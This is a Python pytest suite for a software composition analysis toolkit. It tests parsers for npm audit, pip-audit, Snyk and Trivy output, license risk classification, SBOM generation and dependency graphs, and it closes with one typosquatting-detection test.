"""Comprehensive tests for SCA tools, MONOCYTE agent, and Coverage Analyzer.

Sprint P3-S2: Hybrid Analysis & Software Composition Analysis.
Target: 80+ tests covering all SCA tools, Monocyte agent, and coverage analyzer.
"""

from __future__ import annotations

import asyncio
import json
import os
import tempfile
from pathlib import Path
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

# ---------------------------------------------------------------------------
# SCA Tools imports
# ---------------------------------------------------------------------------
from dark_hemorrhage.mcp.tools.sca import (
    COPYLEFT_LICENSES,
    PERMISSIVE_LICENSES,
    WEAK_COPYLEFT_LICENSES,
    DependencyGraphBuilder,
    DependencyNode,
    DockerSandbox,
    LicenseChecker,
    LicenseFinding,
    LicenseRisk,
    NpmAuditParser,
    PipAuditParser,
    SBOMFormat,
    SCAResult,
    Severity,
    SnykParser,
    TrivyParser,
    VulnerabilityFinding,
    dependency_graph,
    license_check,
    npm_audit_scan,
    parse_npm_ls_json,
    parse_pip_deps_json,
    pip_audit_scan,
    sbom_generate,
    snyk_scan,
    trivy_scan,
)

# ---------------------------------------------------------------------------
# Monocyte imports
# ---------------------------------------------------------------------------
from dark_hemorrhage.agents.monocyte import (
    DependencyConfusionDetector,
    InstallScriptAnalyzer,
    ManifestInfo,
    ManifestParser,
    MonocyteAgent,
    SupplyChainAnalysisResult,
    SupplyChainFinding,
    SupplyChainIncidentDB,
    SupplyChainThreatType,
    ThreatLevel,
    TyposquattingDetector,
    IntegrityValidator,
)

# ---------------------------------------------------------------------------
# Coverage Analyzer imports
# ---------------------------------------------------------------------------
from dark_hemorrhage.core.coverage_analyzer import (
    COMPLIANCE_MAPPINGS,
    DEFAULT_TOOL_COVERAGE,
    WSTG_TEST_CASES,
    CategoryCoverage,
    ComplianceCoverage,
    ComplianceFramework,
    CoverageAnalyzer,
    CoverageGap,
    CoverageReport,
    TestExecution,
    WSTGCategory,
)

from dark_hemorrhage.core.sdk_client import ClaudeSDKClient


# ===========================================================================
# Fixtures
# ===========================================================================

@pytest.fixture
def sandbox() -> DockerSandbox:
    """Create a DockerSandbox for testing."""
    return DockerSandbox(timeout=60, memory_limit="256m")


@pytest.fixture
def mock_sandbox() -> AsyncMock:
    """Create a mocked DockerSandbox."""
    mock = AsyncMock(spec=DockerSandbox)
    mock.run = AsyncMock(return_value=(0, "", ""))
    return mock


@pytest.fixture
def npm_audit_v2_output() -> str:
    """Sample npm audit v2 JSON output."""
    return json.dumps({
        "vulnerabilities": {
            "lodash": {
                "name": "lodash",
                "severity": "high",
                "isDirect": True,
                "range": "<=4.17.20",
                "via": [
                    {
                        "title": "Prototype Pollution",
                        "cve": "CVE-2021-23337",
                        "url": "https://npmjs.com/advisories/1673",
                    }
                ],
                "fixAvailable": {
                    "name": "lodash",
                    "version": "4.17.21",
                },
                "nodes": ["lodash"],
            },
            "minimist": {
                "name": "minimist",
                "severity": "critical",
                "isDirect": False,
                "range": "<1.2.6",
                "via": [
                    {
                        "title": "Prototype Pollution",
                        "cve": ["CVE-2021-44906"],
                        "url": "https://npmjs.com/advisories/1088",
                    }
                ],
                "fixAvailable": True,
                "nodes": ["mkdirp", "minimist"],
            },
        }
    })


@pytest.fixture
def npm_audit_v1_output() -> str:
    """Sample npm audit v1 JSON output (legacy)."""
    return json.dumps({
        "advisories": {
            "1673": {
                "module_name": "lodash",
                "severity": "high",
                "cves": ["CVE-2021-23337"],
                "title": "Prototype Pollution",
                "overview": "Lodash prototype pollution vulnerability",
                "vulnerable_versions": "<=4.17.20",
                "patched_versions": ">=4.17.21",
                "recommendation": "Upgrade to lodash@4.17.21",
                "url": "https://npmjs.com/advisories/1673",
                "findings": [{"version": "4.17.15"}],
            }
        }
    })


@pytest.fixture
def pip_audit_output() -> str:
    """Sample pip-audit JSON output."""
    return json.dumps({
        "dependencies": [
            {
                "name": "django",
                "version": "3.2.0",
                "vulns": [
                    {
                        "id": "CVE-2021-45115",
                        "description": "Django DoS via UserAttributeSimilarityValidator",
                        "fix_versions": ["3.2.11", "4.0.1"],
                        "aliases": [],
                        "severity": "high",
                        "url": "https://nvd.nist.gov/vuln/detail/CVE-2021-45115",
                    }
                ],
            },
            {
                "name": "requests",
                "version": "2.25.0",
                "vulns": [
                    {
                        "id": "PYSEC-2023-74",
                        "description": "Requests SSL cert verification bypass",
                        "fix_versions": ["2.31.0"],
                        "aliases": ["CVE-2023-32681"],
                        "severity": "medium",
                    }
                ],
            },
        ]
    })


@pytest.fixture
def snyk_output() -> str:
    """Sample Snyk test --json output."""
    return json.dumps({
        "vulnerabilities": [
            {
                "title": "SQL Injection",
                "severity": "critical",
                "packageName": "sequelize",
                "version": "5.22.3",
                "identifiers": {
                    "CVE": ["CVE-2023-22578"],
                    "CWE": ["CWE-89"],
                },
                "from": ["myapp", "sequelize"],
                "upgradePath": [False, "sequelize@6.28.0"],
                "cvssScore": 9.8,
                "semver": {"vulnerable": ["<6.28.0"]},
                "fixedIn": ["6.28.0"],
                "url": "https://snyk.io/vuln/SNYK-JS-SEQUELIZE-123",
                "description": "SQL injection via raw queries",
            },
            {
                "title": "Denial of Service",
                "severity": "medium",
                "moduleName": "express",
                "version": "4.17.1",
                "identifiers": {"CVE": [], "CWE": ["CWE-400"]},
                "from": ["myapp", "express", "body-parser"],
                "upgradePath": [],
                "cvssScore": 5.3,
                "description": "DoS via large request body",
            },
        ]
    })


@pytest.fixture
def trivy_output() -> str:
    """Sample Trivy JSON output."""
    return json.dumps({
        "Results": [
            {
                "Target": "package-lock.json",
                "Vulnerabilities": [
                    {
                        "VulnerabilityID": "CVE-2023-44270",
                        "PkgName": "postcss",
                        "InstalledVersion": "7.0.35",
                        "FixedVersion": "8.4.31",
                        "Severity": "MEDIUM",
                        "Title": "PostCSS line return parsing error",
                        "Description": "An issue was found in PostCSS...",
                        "PrimaryURL": "https://nvd.nist.gov/vuln/detail/CVE-2023-44270",
                        "CVSS": {
                            "nvd": {"V3Score": 5.3},
                        },
                    },
                    {
                        "VulnerabilityID": "CVE-2024-4067",
                        "PkgName": "micromatch",
                        "InstalledVersion": "4.0.4",
                        "FixedVersion": "4.0.6",
                        "Severity": "HIGH",
                        "Title": "ReDoS vulnerability",
                        "Description": "Micromatch ReDoS",
                        "PrimaryURL": "https://nvd.nist.gov/vuln/detail/CVE-2024-4067",
                    },
                ],
            }
        ]
    })


@pytest.fixture
def cyclonedx_sbom() -> dict:
    """Sample CycloneDX SBOM."""
    return {
        "bomFormat": "CycloneDX",
        "specVersion": "1.4",
        "components": [
            {
                "name": "express",
                "version": "4.18.2",
                "licenses": [{"license": {"id": "MIT"}}],
            },
            {
                "name": "mysql2",
                "version": "3.6.0",
                "licenses": [{"license": {"id": "GPL-3.0"}}],
            },
            {
                "name": "custom-lib",
                "version": "1.0.0",
                "licenses": [{"license": {"name": "CustomLicense-1.0"}}],
            },
        ],
    }


@pytest.fixture
def coverage_analyzer() -> CoverageAnalyzer:
    """Create a CoverageAnalyzer with default tool coverage."""
    return CoverageAnalyzer()


@pytest.fixture
def mock_sdk_client() -> MagicMock:
    """Create a mocked ClaudeSDKClient."""
    mock = MagicMock(spec=ClaudeSDKClient)
    mock.send_message = AsyncMock()
    mock.analyze_with_tools = AsyncMock()
    return mock


# ===========================================================================
# 1. SCA TOOLS TESTS
# ===========================================================================

# ---- Severity Parsing Tests ----

class TestSeverity:
    """Tests for Severity enum and parsing."""

    def test_severity_from_critical(self):
        assert Severity.from_string("critical") == Severity.CRITICAL

    def test_severity_from_high(self):
        assert Severity.from_string("high") == Severity.HIGH

    def test_severity_from_moderate(self):
        """npm uses 'moderate' instead of 'medium'."""
        assert Severity.from_string("moderate") == Severity.MEDIUM

    def test_severity_from_medium(self):
        assert Severity.from_string("medium") == Severity.MEDIUM

    def test_severity_from_low(self):
        assert Severity.from_string("low") == Severity.LOW

    def test_severity_from_info(self):
        assert Severity.from_string("info") == Severity.INFO

    def test_severity_from_negligible(self):
        assert Severity.from_string("negligible") == Severity.INFO

    def test_severity_from_unknown(self):
        assert Severity.from_string("garbage") == Severity.UNKNOWN

    def test_severity_case_insensitive(self):
        assert Severity.from_string("CRITICAL") == Severity.CRITICAL
        assert Severity.from_string("High") == Severity.HIGH


# ---- VulnerabilityFinding Tests ----

class TestVulnerabilityFinding:
    """Tests for VulnerabilityFinding data class."""

    def test_to_dict(self):
        finding = VulnerabilityFinding(
            tool="npm_audit",
            package_name="lodash",
            installed_version="4.17.15",
            severity=Severity.HIGH,
            cve_ids=["CVE-2021-23337"],
            title="Prototype Pollution",
        )
        d = finding.to_dict()
        assert d["tool"] == "npm_audit"
        assert d["package_name"] == "lodash"
        assert d["severity"] == "high"
        assert "CVE-2021-23337" in d["cve_ids"]

    def test_default_fields(self):
        finding = VulnerabilityFinding(
            tool="test", package_name="pkg", installed_version="1.0",
            severity=Severity.LOW,
        )
        assert finding.cve_ids == []
        assert finding.is_direct is True
        assert finding.cvss_score is None


# ---- SCAResult Tests ----

class TestSCAResult:
    """Tests for SCAResult data class."""

    def test_severity_summary(self):
        findings = [
            VulnerabilityFinding(tool="t", package_name="a", installed_version="1", severity=Severity.CRITICAL),
            VulnerabilityFinding(tool="t", package_name="b", installed_version="1", severity=Severity.CRITICAL),
            VulnerabilityFinding(tool="t", package_name="c", installed_version="1", severity=Severity.HIGH),
            VulnerabilityFinding(tool="t", package_name="d", installed_version="1", severity=Severity.MEDIUM),
            VulnerabilityFinding(tool="t", package_name="e", installed_version="1", severity=Severity.LOW),
        ]
        result = SCAResult(tool="test", target="/app", success=True, findings=findings)
        summary = result.severity_summary()
        assert summary["critical"] == 2
        assert summary["high"] == 1
        assert summary["medium"] == 1
        assert summary["low"] == 1
        assert summary["total"] == 5

    def test_empty_result(self):
        result = SCAResult(tool="test", target="/app", success=True)
        assert result.total_findings == 0
        assert result.critical_count == 0

    def test_to_dict_with_error(self):
        result = SCAResult(tool="test", target="/app", success=False, error="Docker not found")
        d = result.to_dict()
        assert d["error"] == "Docker not found"
        assert d["success"] is False

    def test_to_dict_with_license_findings(self):
        lf = LicenseFinding(
            package_name="pkg", version="1.0", license_id="GPL-3.0",
            license_name="GPL-3.0", risk=LicenseRisk.HIGH,
        )
        result = SCAResult(tool="test", target="/app", success=True, license_findings=[lf])
        d = result.to_dict()
        assert "license_findings" in d
        assert len(d["license_findings"]) == 1


# ---- NPM Audit Parser Tests ----

class TestNpmAuditParser:
    """Tests for NpmAuditParser."""

    def test_parse_v2_format(self, npm_audit_v2_output):
        findings = NpmAuditParser.parse(npm_audit_v2_output, "/app")
        assert len(findings) == 2
        lodash = next(f for f in findings if f.package_name == "lodash")
        assert lodash.severity == Severity.HIGH
        assert "CVE-2021-23337" in lodash.cve_ids
        assert lodash.is_direct is True

    def test_parse_v2_indirect_dep(self, npm_audit_v2_output):
        findings = NpmAuditParser.parse(npm_audit_v2_output, "/app")
        minimist = next(f for f in findings if f.package_name == "minimist")
        assert minimist.severity == Severity.CRITICAL
        assert minimist.is_direct is False

    def test_parse_v1_format(self, npm_audit_v1_output):
        findings = NpmAuditParser.parse(npm_audit_v1_output, "/app")
        assert len(findings) == 1
        assert findings[0].package_name == "lodash"
        assert "CVE-2021-23337" in findings[0].cve_ids

    def test_parse_invalid_json(self):
        findings = NpmAuditParser.parse("not valid json", "/app")
        assert findings == []

    def test_parse_empty_vulnerabilities(self):
        findings = NpmAuditParser.parse(json.dumps({"vulnerabilities": {}}), "/app")
        assert findings == []

    def test_parse_fix_recommendation(self, npm_audit_v2_output):
        findings = NpmAuditParser.parse(npm_audit_v2_output, "/app")
        lodash = next(f for f in findings if f.package_name == "lodash")
        assert "lodash" in lodash.fix_recommendation
        assert "4.17.21" in lodash.fix_recommendation


# ---- pip-audit Parser Tests ----

class TestPipAuditParser:
    """Tests for PipAuditParser."""

    def test_parse_standard_output(self, pip_audit_output):
        findings = PipAuditParser.parse(pip_audit_output)
        assert len(findings) == 2

    def test_parse_cve_ids(self, pip_audit_output):
        findings = PipAuditParser.parse(pip_audit_output)
        django = next(f for f in findings if f.package_name == "django")
        assert "CVE-2021-45115" in django.cve_ids

    def test_parse_aliases(self, pip_audit_output):
        findings = PipAuditParser.parse(pip_audit_output)
        requests = next(f for f in findings if f.package_name == "requests")
        assert "CVE-2023-32681" in requests.cve_ids

    def test_parse_fix_versions(self, pip_audit_output):
        findings = PipAuditParser.parse(pip_audit_output)
        django = next(f for f in findings if f.package_name == "django")
        assert "3.2.11" in django.fixed_version

    def test_parse_invalid_json(self):
        findings = PipAuditParser.parse("invalid json")
        assert findings == []

    def test_parse_empty_dependencies(self):
        findings = PipAuditParser.parse(json.dumps({"dependencies": []}))
        assert findings == []

    def test_parse_pysec_id(self, pip_audit_output):
        findings = PipAuditParser.parse(pip_audit_output)
        requests = next(f for f in findings if f.package_name == "requests")
        # PYSEC ID should be included along with CVE alias
        assert any("PYSEC" in cve or "CVE" in cve for cve in requests.cve_ids)


# ---- Snyk Parser Tests ----

class TestSnykParser:
    """Tests for SnykParser."""

    def test_parse_vulnerabilities(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        assert len(findings) == 2

    def test_parse_cve_identifiers(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        seq = next(f for f in findings if f.package_name == "sequelize")
        assert "CVE-2023-22578" in seq.cve_ids

    def test_parse_cvss_score(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        seq = next(f for f in findings if f.package_name == "sequelize")
        assert seq.cvss_score == 9.8

    def test_parse_is_direct(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        seq = next(f for f in findings if f.package_name == "sequelize")
        assert seq.is_direct is True  # from path is [myapp, sequelize]
        expr = next(f for f in findings if f.package_name == "express")
        assert expr.is_direct is False  # from path is [myapp, express, body-parser]

    def test_parse_upgrade_path(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        seq = next(f for f in findings if f.package_name == "sequelize")
        assert "sequelize@6.28.0" in seq.fix_recommendation

    def test_parse_invalid_json(self):
        findings = SnykParser.parse("not json")
        assert findings == []

    def test_parse_module_name_fallback(self, snyk_output):
        findings = SnykParser.parse(snyk_output)
        expr = next(f for f in findings if f.package_name == "express")
        assert expr.package_name == "express"


# ---- Trivy Parser Tests ----

class TestTrivyParser:
    """Tests for TrivyParser."""

    def test_parse_results(self, trivy_output):
        findings = TrivyParser.parse(trivy_output)
        assert len(findings) == 2

    def test_parse_cve_id(self, trivy_output):
        findings = TrivyParser.parse(trivy_output)
        postcss = next(f for f in findings if f.package_name == "postcss")
        assert "CVE-2023-44270" in postcss.cve_ids

    def test_parse_cvss_nvd(self, trivy_output):
        findings = TrivyParser.parse(trivy_output)
        postcss = next(f for f in findings if f.package_name == "postcss")
        assert postcss.cvss_score == 5.3

    def test_parse_fix_version(self, trivy_output):
        findings = TrivyParser.parse(trivy_output)
        postcss = next(f for f in findings if f.package_name == "postcss")
        assert postcss.fixed_version == "8.4.31"

    def test_parse_invalid_json(self):
        findings = TrivyParser.parse("not json")
        assert findings == []

    def test_parse_no_vulnerabilities(self):
        data = json.dumps({"Results": [{"Target": "test", "Vulnerabilities": None}]})
        findings = TrivyParser.parse(data)
        assert findings == []

    def test_parse_empty_results(self):
        findings = TrivyParser.parse(json.dumps({"Results": []}))
        assert findings == []


# ---- Docker Sandbox Tests ----

class TestDockerSandbox:
    """Tests for DockerSandbox configuration."""

    def test_default_config(self):
        sb = DockerSandbox()
        assert sb.timeout == 300
        assert sb.network_enabled is True
        assert sb.memory_limit == "512m"

    def test_custom_config(self):
        sb = DockerSandbox(timeout=60, network_enabled=False, memory_limit="1g", cpu_limit=2.0)
        assert sb.timeout == 60
        assert sb.network_enabled is False
        assert sb.memory_limit == "1g"
        assert sb.cpu_limit == 2.0


# ---- npm_audit_scan Tests ----

class TestNpmAuditScan:
    """Tests for npm_audit_scan function."""

    @pytest.mark.asyncio
    async def test_missing_package_json(self, tmp_path):
        result = await npm_audit_scan(str(tmp_path))
        assert result.success is False
        assert "package.json" in result.error

    @pytest.mark.asyncio
    async def test_scan_with_mock_sandbox(self, tmp_path, npm_audit_v2_output):
        (tmp_path / "package.json").write_text("{}")
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(1, npm_audit_v2_output, ""))
        result = await npm_audit_scan(str(tmp_path), sandbox=mock_sb)
        assert result.success is True
        assert len(result.findings) == 2
        assert result.tool == "npm_audit"

    @pytest.mark.asyncio
    async def test_production_only_flag(self, tmp_path, npm_audit_v2_output):
        (tmp_path / "package.json").write_text("{}")
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, npm_audit_v2_output, ""))
        result = await npm_audit_scan(str(tmp_path), sandbox=mock_sb, production_only=True)
        assert result.metadata["production_only"] is True


# ---- pip_audit_scan Tests ----

class TestPipAuditScan:
    """Tests for pip_audit_scan function."""

    @pytest.mark.asyncio
    async def test_missing_requirements(self, tmp_path):
        result = await pip_audit_scan(str(tmp_path))
        assert result.success is False
        assert "requirements.txt" in result.error

    @pytest.mark.asyncio
    async def test_scan_with_findings(self, tmp_path, pip_audit_output):
        (tmp_path / "requirements.txt").write_text("django==3.2.0\nrequests==2.25.0\n")
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(1, pip_audit_output, ""))
        result = await pip_audit_scan(str(tmp_path), sandbox=mock_sb)
        assert result.success is True
        assert len(result.findings) == 2

    @pytest.mark.asyncio
    async def test_custom_requirements_file(self, tmp_path, pip_audit_output):
        (tmp_path / "reqs-dev.txt").write_text("flask==2.0.0\n")
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, pip_audit_output, ""))
        result = await pip_audit_scan(str(tmp_path), sandbox=mock_sb, requirements_file="reqs-dev.txt")
        assert result.metadata["requirements_file"] == "reqs-dev.txt"


# ---- snyk_scan Tests ----

class TestSnykScan:
    """Tests for snyk_scan function."""

    @pytest.mark.asyncio
    async def test_scan_with_findings(self, tmp_path, snyk_output):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(1, snyk_output, ""))
        result = await snyk_scan(str(tmp_path), sandbox=mock_sb, snyk_token="test-token")
        assert result.success is True
        assert len(result.findings) == 2
        assert result.metadata["authenticated"] is True

    @pytest.mark.asyncio
    async def test_scan_unauthenticated(self, tmp_path):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, json.dumps({"vulnerabilities": []}), ""))
        result = await snyk_scan(str(tmp_path), sandbox=mock_sb)
        assert result.metadata["authenticated"] is False


# ---- trivy_scan Tests ----

class TestTrivyScan:
    """Tests for trivy_scan function."""

    @pytest.mark.asyncio
    async def test_fs_scan(self, tmp_path, trivy_output):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, trivy_output, ""))
        result = await trivy_scan(str(tmp_path), sandbox=mock_sb, scan_type="fs")
        assert result.success is True
        assert len(result.findings) == 2

    @pytest.mark.asyncio
    async def test_severity_filter(self, tmp_path, trivy_output):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, trivy_output, ""))
        result = await trivy_scan(
            str(tmp_path), sandbox=mock_sb,
            severity_filter=["CRITICAL", "HIGH"],
        )
        assert result.metadata["severity_filter"] == ["CRITICAL", "HIGH"]

    @pytest.mark.asyncio
    async def test_unsupported_scan_type(self, tmp_path):
        result = await trivy_scan(str(tmp_path), scan_type="invalid_type")
        assert result.success is False
        assert "Unsupported" in result.error

    @pytest.mark.asyncio
    async def test_image_scan(self):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, json.dumps({"Results": []}), ""))
        result = await trivy_scan("nginx:latest", sandbox=mock_sb, scan_type="image")
        assert result.metadata["scan_type"] == "image"


# ---- sbom_generate Tests ----

class TestSbomGenerate:
    """Tests for sbom_generate function."""

    @pytest.mark.asyncio
    async def test_cyclonedx_format(self, tmp_path, cyclonedx_sbom):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, json.dumps(cyclonedx_sbom), ""))
        result = await sbom_generate(str(tmp_path), sandbox=mock_sb, output_format=SBOMFormat.CYCLONEDX)
        assert result.success is True
        assert result.sbom is not None
        assert result.sbom["bomFormat"] == "CycloneDX"

    @pytest.mark.asyncio
    async def test_spdx_format(self, tmp_path):
        spdx = {"spdxVersion": "SPDX-2.3", "packages": []}
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, json.dumps(spdx), ""))
        result = await sbom_generate(str(tmp_path), sandbox=mock_sb, output_format=SBOMFormat.SPDX)
        assert result.success is True
        assert result.metadata["format"] == "spdx"

    @pytest.mark.asyncio
    async def test_sbom_parse_failure(self, tmp_path):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(1, "not json", "error"))
        result = await sbom_generate(str(tmp_path), sandbox=mock_sb)
        assert result.success is False


# ---- License Checker Tests ----

class TestLicenseChecker:
    """Tests for LicenseChecker."""

    def test_classify_copyleft(self):
        checker = LicenseChecker()
        assert checker.classify_license("GPL-3.0") == LicenseRisk.HIGH
        assert checker.classify_license("AGPL-3.0") == LicenseRisk.HIGH

    def test_classify_weak_copyleft(self):
        checker = LicenseChecker()
        assert checker.classify_license("LGPL-2.1") == LicenseRisk.MEDIUM
        assert checker.classify_license("MPL-2.0") == LicenseRisk.MEDIUM

    def test_classify_permissive(self):
        checker = LicenseChecker()
        assert checker.classify_license("MIT") == LicenseRisk.LOW
        assert checker.classify_license("Apache-2.0") == LicenseRisk.LOW

    def test_classify_unknown(self):
        checker = LicenseChecker()
        assert checker.classify_license("WeirdLicense-1.0") == LicenseRisk.UNKNOWN

    def test_check_package_high_risk(self):
        checker = LicenseChecker()
        finding = checker.check_package("mysql2", "3.6.0", "GPL-3.0")
        assert finding.risk == LicenseRisk.HIGH
        assert "source code disclosure" in finding.reason

    def test_check_package_unknown_risk(self):
        checker = LicenseChecker()
        finding = checker.check_package("custom", "1.0", "Proprietary-1.0")
        assert finding.risk == LicenseRisk.UNKNOWN
        assert "manual review" in finding.reason

    def test_parse_cyclonedx_licenses(self, cyclonedx_sbom):
        checker = LicenseChecker()
        findings = checker.parse_sbom_licenses(cyclonedx_sbom)
        assert len(findings) == 3
        gpl = next(f for f in findings if f.package_name == "mysql2")
        assert gpl.risk == LicenseRisk.HIGH
        mit = next(f for f in findings if f.package_name == "express")
        assert mit.risk == LicenseRisk.LOW

    def test_parse_spdx_licenses(self):
        spdx = {
            "packages": [
                {
                    "name": "fastify",
                    "versionInfo": "4.0.0",
                    "licenseConcluded": "MIT",
                },
                {
                    "name": "gpl-lib",
                    "versionInfo": "1.0.0",
                    "licenseConcluded": "GPL-3.0",
                },
            ]
        }
        checker = LicenseChecker()
        findings = checker.parse_sbom_licenses(spdx)
        assert len(findings) == 2

    def test_custom_denied_licenses(self):
        checker = LicenseChecker(denied_licenses={"MIT"})
        assert checker.classify_license("MIT") == LicenseRisk.HIGH


# ---- license_check function Tests ----

class TestLicenseCheck:
    """Tests for license_check function."""

    @pytest.mark.asyncio
    async def test_license_check_success(self, tmp_path, cyclonedx_sbom):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, json.dumps(cyclonedx_sbom), ""))
        result = await license_check(str(tmp_path), sandbox=mock_sb)
        assert result.success is True
        assert len(result.license_findings) > 0

    @pytest.mark.asyncio
    async def test_license_check_sbom_failure(self, tmp_path):
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(1, "error", "failed"))
        result = await license_check(str(tmp_path), sandbox=mock_sb)
        assert result.success is False


# ---- Dependency Graph Tests ----

class TestDependencyGraphBuilder:
    """Tests for DependencyGraphBuilder."""

    def test_add_node(self):
        builder = DependencyGraphBuilder()
        node = builder.add_node("express", "4.18.2", is_direct=True)
        assert node.name == "express"
        assert "express@4.18.2" in builder.nodes

    def test_add_edge(self):
        builder = DependencyGraphBuilder()
        builder.add_node("express", "4.18.2")
        builder.add_node("body-parser", "1.20.0", is_direct=False)
        builder.add_edge("express", "4.18.2", "body-parser", "1.20.0")
        assert "body-parser@1.20.0" in builder.nodes["express@4.18.2"].dependencies

    def test_attach_vulnerabilities(self):
        builder = DependencyGraphBuilder()
        builder.add_node("lodash", "4.17.15")
        finding = VulnerabilityFinding(
            tool="test", package_name="lodash",
            installed_version="4.17.15", severity=Severity.HIGH,
        )
        builder.attach_vulnerabilities([finding])
        assert len(builder.nodes["lodash@4.17.15"].vulnerabilities) == 1

    def test_attach_vulnerabilities_creates_missing_node(self):
        builder = DependencyGraphBuilder()
        finding = VulnerabilityFinding(
            tool="test", package_name="new-pkg",
            installed_version="1.0.0", severity=Severity.LOW,
        )
        builder.attach_vulnerabilities([finding])
        assert "new-pkg@1.0.0" in builder.nodes

    def test_find_transitive_vulnerabilities(self):
        builder = DependencyGraphBuilder()
        builder.add_node("app", "1.0", is_direct=True)
        builder.add_node("lib", "2.0", is_direct=False)
        builder.add_edge("app", "1.0", "lib", "2.0")
        finding = VulnerabilityFinding(
            tool="test", package_name="lib",
            installed_version="2.0", severity=Severity.HIGH,
        )
        builder.attach_vulnerabilities([finding])
        trans = builder.find_transitive_vulnerabilities()
        assert len(trans) == 1
        assert trans[0]["vulnerable_dep"] == "lib@2.0"

    def test_get_depth(self):
        builder = DependencyGraphBuilder()
        builder.add_node("a", "1.0", is_direct=True)
        builder.add_node("b", "1.0", is_direct=False)
        builder.add_node("c", "1.0", is_direct=False)
        builder.add_edge("a", "1.0", "b", "1.0")
        builder.add_edge("b", "1.0", "c", "1.0")
        assert builder.get_depth() == 3

    def test_get_depth_empty(self):
        builder = DependencyGraphBuilder()
        assert builder.get_depth() == 0

    def test_get_stats(self):
        builder = DependencyGraphBuilder()
        builder.add_node("a", "1.0", is_direct=True)
        builder.add_node("b", "1.0", is_direct=False)
        builder.add_edge("a", "1.0", "b", "1.0")
        stats = builder.get_stats()
        assert stats["total_dependencies"] == 2
        assert stats["direct_dependencies"] == 1
        assert stats["transitive_dependencies"] == 1


# ---- parse_npm_ls_json / parse_pip_deps_json Tests ----

class TestDependencyParsing:
    """Tests for dependency tree parsers."""

    def test_parse_npm_ls_json(self):
        data = json.dumps({
            "dependencies": {
                "express": {
                    "version": "4.18.2",
                    "dependencies": {
                        "body-parser": {"version": "1.20.0"},
                    }
                }
            }
        })
        builder = parse_npm_ls_json(data)
        assert "express@4.18.2" in builder.nodes
        assert "body-parser@1.20.0" in builder.nodes
        assert builder.nodes["express@4.18.2"].is_direct is True
        assert builder.nodes["body-parser@1.20.0"].is_direct is False

    def test_parse_npm_ls_invalid_json(self):
        builder = parse_npm_ls_json("not json")
        assert len(builder.nodes) == 0

    def test_parse_pip_deps_json(self):
        data = json.dumps([
            {
                "package": {"package_name": "flask", "installed_version": "2.3.0"},
                "dependencies": [
                    {"package_name": "werkzeug", "installed_version": "2.3.7"},
                    {"package_name": "jinja2", "installed_version": "3.1.2"},
                ],
            }
        ])
        builder = parse_pip_deps_json(data)
        assert "flask@2.3.0" in builder.nodes
        assert "werkzeug@2.3.7" in builder.nodes
        assert builder.nodes["flask@2.3.0"].is_direct is True

    def test_parse_pip_deps_invalid_json(self):
        builder = parse_pip_deps_json("invalid")
        assert len(builder.nodes) == 0


# ---- dependency_graph function Tests ----

class TestDependencyGraphFunction:
    """Tests for dependency_graph async function."""

    @pytest.mark.asyncio
    async def test_npm_ecosystem_detection(self, tmp_path):
        (tmp_path / "package.json").write_text("{}")
        npm_ls = json.dumps({
            "dependencies": {"express": {"version": "4.18.2"}}
        })
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, npm_ls, ""))
        result = await dependency_graph(str(tmp_path), sandbox=mock_sb)
        assert result.success is True
        assert result.metadata["ecosystem"] == "npm"

    @pytest.mark.asyncio
    async def test_pip_ecosystem_detection(self, tmp_path):
        (tmp_path / "requirements.txt").write_text("flask==2.3.0\n")
        pip_deps = json.dumps([
            {"package": {"package_name": "flask", "installed_version": "2.3.0"}, "dependencies": []}
        ])
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, pip_deps, ""))
        result = await dependency_graph(str(tmp_path), sandbox=mock_sb)
        assert result.metadata["ecosystem"] == "pip"

    @pytest.mark.asyncio
    async def test_auto_detection_failure(self, tmp_path):
        result = await dependency_graph(str(tmp_path), ecosystem="auto")
        assert result.success is False
        assert "detect" in result.error.lower()

    @pytest.mark.asyncio
    async def test_unsupported_ecosystem(self, tmp_path):
        result = await dependency_graph(str(tmp_path), ecosystem="rust")
        assert result.success is False

    @pytest.mark.asyncio
    async def test_with_vulnerability_findings(self, tmp_path):
        (tmp_path / "package.json").write_text("{}")
        npm_ls = json.dumps({"dependencies": {"lodash": {"version": "4.17.15"}}})
        mock_sb = AsyncMock(spec=DockerSandbox)
        mock_sb.run = AsyncMock(return_value=(0, npm_ls, ""))
        vuln = VulnerabilityFinding(
            tool="npm_audit", package_name="lodash",
            installed_version="4.17.15", severity=Severity.HIGH,
        )
        result = await dependency_graph(str(tmp_path), sandbox=mock_sb, vulnerability_findings=[vuln])
        assert result.metadata["vulnerable_dependencies"] >= 1


# ===========================================================================
# 2. MONOCYTE AGENT TESTS
# ===========================================================================

class TestTyposquattingDetector:
    """Tests for TyposquattingDetector."""

    def test_detect_npm_typosquat(self):
        findings = TyposquattingDetector.check_typosquatting("expresss", "npm")
        assert len(findings) >= 1
